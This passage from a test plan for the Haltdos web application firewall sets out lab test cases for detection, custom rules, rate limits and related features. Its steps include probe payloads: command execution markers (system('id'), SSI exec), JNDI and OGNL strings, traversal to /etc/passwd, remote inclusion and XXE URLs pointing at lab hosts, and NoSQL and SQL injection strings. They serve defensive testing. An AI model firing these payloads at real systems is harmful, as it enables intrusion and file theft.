**Test Procedure:**

1. Send `?q=<?php system('id'); ?>` (encoded).
2. Send inert JNDI marker `?q=${jndi:ldap://lab.invalid/a}` and in headers (`User-Agent`, `X-Api-Version`).
3. Send OGNL-style marker for Struts2 in `Content-Type: %{(#a=1)}`.
4. Check the backend access/echo log: did the request reach the origin?
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Markers are mitigated and logged under RCE / framework rules (signature groups: RCE Commands, Struts2, Java). Record which locations (header vs body) were covered.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-015: LFI and path traversal

**Test Case ID:** WAF-015

**Feature:** LFI and path traversal

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1046

**Objective:** Verify detection of traversal sequences and sensitive file targets.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. `?file=../../../../etc/passwd`.
2. `?file=..%2f..%2f..%2fetc%2fpasswd`.
3. `?file=....//....//etc/passwd`.
4. Windows: `?file=..\..\windows\win.ini`.
5. `?file=/etc/passwd%00.png`.
6. Check the backend access/echo log: did the request reach the origin?
7. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
All variants are mitigated and logged; baseline `?file=readme.txt` passes.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-016: Remote File Inclusion

**Test Case ID:** WAF-016

**Feature:** Remote File Inclusion

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify detection of remote URL inclusion in file/page parameters.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Lab collaborator host that serves a harmless text file; origin does not actually include it.

**Test Procedure:**

1. `?page=http://lab-host.example/inc.txt`.
2. `?page=//lab-host.example/inc.txt`.
3. `?page=ftp://lab-host.example/inc.txt`.
4. Check the lab host access log for any callback.
5. Check the backend access/echo log: did the request reach the origin?
6. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Requests are mitigated and logged under RFI rules; no callback is seen at the lab host.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-017: XML External Entity (XXE)

**Test Case ID:** WAF-017

**Feature:** XML External Entity (XXE)

**Edition:** NOT VERIFIED (XML Policy page lists size limits only)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/xml_policy

**Objective:** Determine whether Haltdos blocks external-entity declarations.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Origin XML endpoint with entity expansion DISABLED; lab collaborator host.

**Test Procedure:**

1. Baseline XML POST with `Content-Type: application/xml`.
2. Send an XML body with `<!DOCTYPE d [<!ENTITY x SYSTEM "http://lab-host.example/x">]><d>&x;</d>`.
3. Repeat with `text/xml` and with a UTF-16 encoded body.
4. Check the backend access/echo log: did the request reach the origin?
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.
6. Check the lab host log for callbacks.

**Expected Result:**
Documentation does not state XXE handling, so the outcome is evidence-gathering. A secure result is mitigation + no callback; record the mechanism (signature vs XML policy) if blocked.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-018: XML bomb / oversized XML structures

**Test Case ID:** WAF-018

**Feature:** XML bomb / oversized XML structures

**Edition:** P+E (XML Policy)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/xml_policy

**Objective:** Verify XML Policy limits stop deeply nested or very large XML.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. XML Policy defaults per docs: Max Depth 100, Max Children 100, Max Attributes 100. Origin has entity expansion disabled.

**Test Procedure:**

1. Generate XML nested 150 levels deep (`python3 -c "print('<a>'*150+'x'+'</a>'*150)"`) and POST it.
2. Generate an element with 200 children and POST.
3. Generate an element with 150 attributes and POST.
4. Post a normal 10-level document as baseline.
5. Optional isolated lab only: 3-level entity-expansion sample (KB 1058).
6. Check the backend access/echo log: did the request reach the origin?
7. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Over-limit documents are dropped and logged; baseline passes. Confirm limits match the configured values (docs show conflicting min/max text).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-019: JSON injection and NoSQL operators

**Test Case ID:** WAF-019

**Feature:** JSON injection and NoSQL operators

**Edition:** P+E (JSON Policy)

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1061

**Objective:** Verify detection of operator/structure injection in JSON.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. JSON Policy enabled for the profile (Supported Header application/json).

**Test Procedure:**

1. Baseline `{"user":"alice","pass":"x"}`.
2. NoSQL operator: `{"user":{"$ne":null},"pass":{"$ne":null}}`.
3. Key injection: `{"user":"a","isAdmin":true}` (observe only).
4. JSON-embedded SQLi `{"id":"1' OR '1'='1"}`.
5. Check the backend access/echo log: did the request reach the origin?
6. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Operator and SQLi payloads are mitigated if matched by signatures; mass-assignment style payloads are an application issue and may pass (record). Baseline passes.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-020: CSRF protection (cookie-based)

**Test Case ID:** WAF-020

**Feature:** CSRF protection (cookie-based)

**Edition:** NOT STATED per edition

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/web_policy

**Objective:** Verify Web Policy CSRF protection blocks state-changing requests without a valid token.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Web Policy CSRF = Enable; Advance Settings > Web Security CSRF cookie expiry > 0 (docs: 0 disables). See KB 1059.

**Test Procedure:**

1. Load a form page in a browser; capture the CSRF cookie/token the WAF sets.
2. Submit the form normally; confirm success.
3. Replay the POST with curl without the CSRF cookie/token.
4. Replay with a modified token and with an expired token (> CSRF Token Validity, default 60 s).
5. Check the backend access/echo log: did the request reach the origin?
6. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Valid submissions pass; missing, tampered and expired tokens are mitigated and logged.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-021: Server-side signature groups (OS / framework / SSI)

**Test Case ID:** WAF-021

**Feature:** Server-side signature groups (OS / framework / SSI)

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Exercise representative payloads from each documented signature group.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Profile Application Framework/Language set to match the lab app.

**Test Procedure:**

1. Unix: `?q=/bin/sh`; Windows: `?q=cmd.exe /c dir`.
2. SSI: `?q=<!--#exec cmd="id"-->`.
3. Insecure object reference style: sequential id probing is application logic (record only).
4. .NET / Java / PHP markers: `?q=__VIEWSTATE`, `?q=java.lang.Runtime`, `?q=php://input`.
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Payloads that match documented groups (OS, .NET, Java, PHP, Struts2, SSI, SQLi, XSS, LFI, RFI, RCE) are mitigated; unmatched items are recorded as coverage gaps.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-022: OWASP Top 10 sweep with a scanner

**Test Case ID:** WAF-022

**Feature:** OWASP Top 10 sweep with a scanner

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf

**Objective:** Measure breadth of OWASP Top 10 coverage against a vulnerable lab app.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. OWASP Juice Shop or DVWA behind the WAF; OWASP ZAP or Burp Scanner (authorized lab).

**Test Procedure:**

1. Run the scanner directly against the origin (no WAF) and save the findings.
2. Run the same scan through the WAF in MITIGATION.
3. Compare findings per OWASP category (A01-A10).
4. Review incidents by rule name.

**Expected Result:**
Injection, XSS and file-inclusion findings drop sharply through the WAF. Categories that are logic/authorization issues (access control, design flaws) are expected to remain; record them. Do not read WAF blocking as proof that the app is secure.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-023: CVE signature coverage and virtual patching

**Test Case ID:** WAF-023

**Feature:** CVE signature coverage and virtual patching

**Edition:** E only (comparison table)

**Documentation Reference:** https://docs.haltdos.com/professional/comparison/

**Objective:** Verify that known-CVE exploit attempts are mitigated while the origin is vulnerable.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Intentionally vulnerable lab container for a recent CVE; signatures updated.

**Test Procedure:**

1. Confirm signature update status (Signatures page; docs: daily updates).
2. Send the public exploit request in a harmless form (version-check or marker).
3. With WAF in BYPASS, confirm the lab app is exploitable; switch to MITIGATION.
4. Resend and verify mitigation.
5. Document how 'Automated Patches' from a scan report is applied (v9 overview): NOT VERIFIED procedure.

**Expected Result:**
Exploit attempt is blocked with a CVE/framework signature in MITIGATION and succeeds in BYPASS. Record rule ID and signature version.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-024: Signature status: disable, stage and restore

**Test Case ID:** WAF-024

**Feature:** Signature status: disable, stage and restore

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify PROD / STAGED / AUTO / DISABLED signature statuses behave differently.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Identify the rule ID that blocked the SQLi probe.

**Test Procedure:**

1. Set the rule to STAGED; resend the probe; check the event (staged match is reported separately).
2. Set DISABLED; resend; confirm it passes (or is caught by another rule).
3. Set PROD; resend; confirm mitigation again.
4. Use Update Status for multiple rules at once.

**Expected Result:**
STAGED: logged as staged match and not enforced; DISABLED: not evaluated; PROD: enforced.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-025: Custom signature via Firewall Rule

**Test Case ID:** WAF-025

**Feature:** Custom signature via Firewall Rule

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/firewall_rules

**Objective:** Verify a custom pattern is enforced.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Profile > Rules > Firewall Rules > Add Rule.

**Test Procedure:**

1. Create rule: URI `/search`, Method GET, Match Condition Pattern Match, pattern `(?i)forbidden-term`, action Drop & Record Request, priority 0.
2. Send `/search?q=Forbidden-Term` and `/search?q=allowed`.
3. Check the backend access/echo log: did the request reach the origin?
4. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Matching request dropped and logged with the custom rule name/message; non-matching passes. Custom rules take precedence over managed rule sets.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-026: Machine-learning zero-day detection

**Test Case ID:** WAF-026

**Feature:** Machine-learning zero-day detection

**Edition:** E (AI-based detection)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/machine-learning

**Objective:** Verify Learning Only then Learn & Mitigate flow and ML scoring.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Listener > Learning available; see KB 1002 (sample rate ~30% during learning).

**Test Procedure:**

1. Set Learning Mode = LEARNING ONLY with a Sampling Rate; replay 1,000+ normal requests over several URLs.
2. Review Discovery for auto-profiled URLs.
3. Switch to LEARN & MITIGATE (Sampling ~10-30%).
4. Send a novel anomalous request that no signature covers (unusual param types/length for a learned URL).
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Anomalous request receives a suspicion score and is mitigated/logged per ML configuration; normal replay traffic is unaffected. Thresholds are NOT STATED in docs: record observed behaviour.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-027: Application-context profile settings

**Test Case ID:** WAF-027

**Feature:** Application-context profile settings

**Edition:** Edition not stated

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/settings

**Objective:** Check that Application Type/Framework/Language/Server/Database/OS settings are accepted and do not cause false positives.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Set Application Framework = WordPress, Language = PHP, Server = APACHE, Database = MYSQL, OS = Unix.
2. Run baseline requests and the SQLi/XSS probes.
3. Switch to settings that do NOT match the app and repeat.
4. Compare detections and false positives.

**Expected Result:**
Settings save and deploy; baseline unaffected. Any change in detection between matching/non-matching context is recorded (docs do not describe the effect precisely).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

## 9.2 WAF Rules and Custom Policies (Area B)

Each of the 13 documented rule types plus priorities, conditions, regex, request/response phase, variables, exceptions, staging and the action matrix. Custom rules are evaluated for each request and hold higher priority than managed rule-set rules; conditions inside one rule are combined with AND.

#### WAF-028: Firewall Rule: scope, match type, priority

**Test Case ID:** WAF-028

**Feature:** Firewall Rule: scope, match type, priority

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/firewall_rules

**Objective:** Verify URI/method scoping, Pattern Match vs Pattern not Match and lower-number-first priority.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Create Rule A priority 10: URI `/admin`, Pattern Match `.*`, action Record Request.
2. Create Rule B priority 0: URI `/admin`, action Drop & Record Request.
3. Request `/admin`; observe which rule's action applies and the event order.
4. Change priorities (A=0, B=10) and repeat.
5. Request `/public` (out of scope) and `POST /admin` if Method limited to GET.

**Expected Result:**
Lower priority number is evaluated first; out-of-scope URI/method is unaffected; events show the matching rule names.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-029: Firewall Rule: action variants

**Test Case ID:** WAF-029

**Feature:** Firewall Rule: action variants

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/firewall_rules

**Objective:** Verify Redirect, Send Custom Response, Send Response with Status Code, Change Response Code, Send Empty Response, Captcha.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Create one rule per action on distinct URIs (`/r1`..`/r6`).
2. Request each URI with curl -ski; record status and body.
3. Check Incidents for each.
4. Check the backend access/echo log: did the request reach the origin?

**Expected Result:**
Each URI returns the configured behaviour (redirect Location, custom HTML, status override, empty page, CAPTCHA page) and is logged; origin hit only where the action permits.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-030: Form Rule: request validation (positive model)

**Test Case ID:** WAF-030

**Feature:** Form Rule: request validation (positive model)

**Edition:** P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/form_rules

**Objective:** Verify Request Validation (body length, header count, request size).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Form Rule on URI `/login` POST.

**Test Procedure:**

1. Set Max Body Length 50, Rule Action DROP.
2. POST a 20-byte body (pass) and a 500-byte body (fail).
3. Set Max Header Count 15 and send a request with 30 headers.
4. Check the backend access/echo log: did the request reach the origin?
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Over-limit requests are dropped and logged; within-limit pass.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-031: Form Rule: field validation (type/length/pattern)

**Test Case ID:** WAF-031

**Feature:** Form Rule: field validation (type/length/pattern)

**Edition:** P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/form_rules

**Objective:** Verify FIELD_TYPE, MIN/MAX_LENGTH, MIN/MAX_VALUE and PATTERN_EXISTS validation.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Form Rule on `/login` with field `age` (Integer, 1-120) and `user` (length 3-20).

**Test Procedure:**

1. POST `age=30&user=alice` (pass).
2. POST `age=abc`, `age=500`, `age=-1`.
3. POST `user=al`, `user=` + 40 chars.
4. Confirm event reason per case.

**Expected Result:**
Invalid values are mitigated per Rule Action; valid values pass. Record whether PATTERN_EXISTS works (listed but not described in docs).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-032: Whitelist Rule: exempt a false positive

**Test Case ID:** WAF-032

**Feature:** Whitelist Rule: exempt a false positive

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/whitelist_rules

**Objective:** Verify a Whitelist Rule exempts a specific rule ID on a specific URI only.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. A legitimate request (e.g. rich text POST to /editor) blocked by a known rule ID.

**Test Procedure:**

1. Reproduce the block and note the rule ID from Incidents.
2. Create Whitelist Rule: URI `/editor`, Method POST, Custom Rule ID = that ID.
3. Resend: should pass.
4. Send the same payload to a different URI (should still be blocked).
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Exemption applies only to the specified URI/method/rule ID.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-033: Global Whitelist Rule

**Test Case ID:** WAF-033

**Feature:** Global Whitelist Rule

**Edition:** E (Global whitelist, comparison table)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/Settings/whitelist

**Objective:** Verify a global whitelist rule exempts a signature across applications.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Two listeners with the same signature hit (Case 9006).

**Test Procedure:**

1. Create a Global Whitelist rule with URI and Rule ID.
2. Send the triggering request through both listeners.
3. Remove the rule and repeat.

**Expected Result:**
Request passes on all listeners while the rule exists and is blocked again once removed.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-034: Rate Limit Rule: rate, burst, duration

**Test Case ID:** WAF-034

**Feature:** Rate Limit Rule: rate, burst, duration

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/ratelimit_rules

**Objective:** Verify Limit Rate / Limit Burst / Limit Duration enforcement.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Rule on `/search`: Limit Rate 5, Limit Burst 10, Duration 1 s, action Drop & Record; a condition is mandatory (e.g. URL pattern).

**Test Procedure:**

1. Send 4 req/s for 10 s (`for i in $(seq 40); do curl -so /dev/null -w "%{http_code}\n" https://<WAF>/search?q=a; sleep 0.25; done`) - expect pass.
2. Send 30 requests as fast as possible.
3. Wait Duration, send 1 request.
4. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Excess requests are dropped; normal pace passes; normal service resumes after the window. Burst must be >= rate.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-035: Rate Limit Rule: Increment On variants and blacklist action

**Test Case ID:** WAF-035

**Feature:** Rate Limit Rule: Increment On variants and blacklist action

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/ratelimit_rules

**Objective:** Verify counting by Request, Request-Size, Response-Size, Total Bandwidth and Temporary Blacklist action.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Profile Temporary Blacklist Duration > 0.

**Test Procedure:**

1. Create rule Increment On Request-Size with a small limit; send large POST bodies.
2. Create rule Increment On Response-Size; download a large file repeatedly.
3. Set action Temporary Blacklist Src IP and trigger it; try other URIs from the same IP.
4. Wait the blacklist duration; retry.

**Expected Result:**
Each counter triggers on its own metric. Blacklisted IP is blocked on all URIs until the duration expires.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-036: Response Rule: replace content

**Test Case ID:** WAF-036

**Feature:** Response Rule: replace content

**Edition:** E (Security Breach Prevention / Response filtering)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/response_rules

**Objective:** Verify REPLACE and REPLACE_ALL on origin response content.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Origin page contains marker `SECRET-12345`.

**Test Procedure:**

1. Create Response Rule on the page URI; action REPLACE (value for marker).
2. Fetch the page through the WAF and compare with a direct origin fetch.
3. Test REPLACE_ALL with two occurrences.
4. Test EMPTY_RESPONSE on another URI.

**Expected Result:**
Marker is replaced/removed in WAF responses only; the origin response is unchanged. Replace parameters are NOT STATED in docs: record the UI fields used.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-037: Behavior Rule: immutable form field (KB 1050)

**Test Case ID:** WAF-037

**Feature:** Behavior Rule: immutable form field (KB 1050)

**Edition:** NOT STATED (Behavior rules)

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1050

**Objective:** Verify a Behavior Rule with a variable detects a modified hidden field.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Variable created under Listener > Variables (v6 doc) and a form with a hidden field.

**Test Procedure:**

1. Follow KB 1050: create the variable, a Variable Rule that stores the field, and a Behavior Rule that drops when the value changes.
2. Submit the form unchanged (pass).
3. Tamper the hidden value with Burp and submit.
4. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Tampered submissions are dropped and logged; unmodified submissions pass. Engine internals are NOT STATED.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-038: Tamper Rule: encrypt / obfuscate / hash

**Test Case ID:** WAF-038

**Feature:** Tamper Rule: encrypt / obfuscate / hash

**Edition:** E (anti-tampering, comparison)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/tamper_rules/

**Objective:** Verify Tamper Actions protect form fields against browser-side tampering (KB 1080).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Tamper Rule on `/login` with secret key; client-side protection enabled in Security Settings.

**Test Procedure:**

1. Open the login page in a browser; view source / DevTools and note field names/values.
2. Compare with the direct origin HTML.
3. Submit the form normally; confirm login works.
4. Replay a captured POST from another session or with modified values.
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Field data is transformed in the delivered page; normal login works; tampered/replayed submissions are mitigated. Transform algorithm is NOT STATED.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-039: Correlation Rule: AND of two rules

**Test Case ID:** WAF-039

**Feature:** Correlation Rule: AND of two rules

**Edition:** E (Correlation engine)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/correlation_rules

**Objective:** Verify a Correlation Rule fires only when all referenced rules match.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Two Firewall Rules with action Record Request: R1 (URL /x), R2 (header X-Test: 1).

**Test Procedure:**

1. Create Correlation Rule with conditions Rule ID R1 = MATCH and R2 = MATCH, action Drop & Record.
2. Request /x only; request with header only; request with both.
3. Create a variant with R2 = NO MATCH.

**Expected Result:**
Only the request that satisfies all conditions is dropped. Time windows/counters are NOT STATED.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

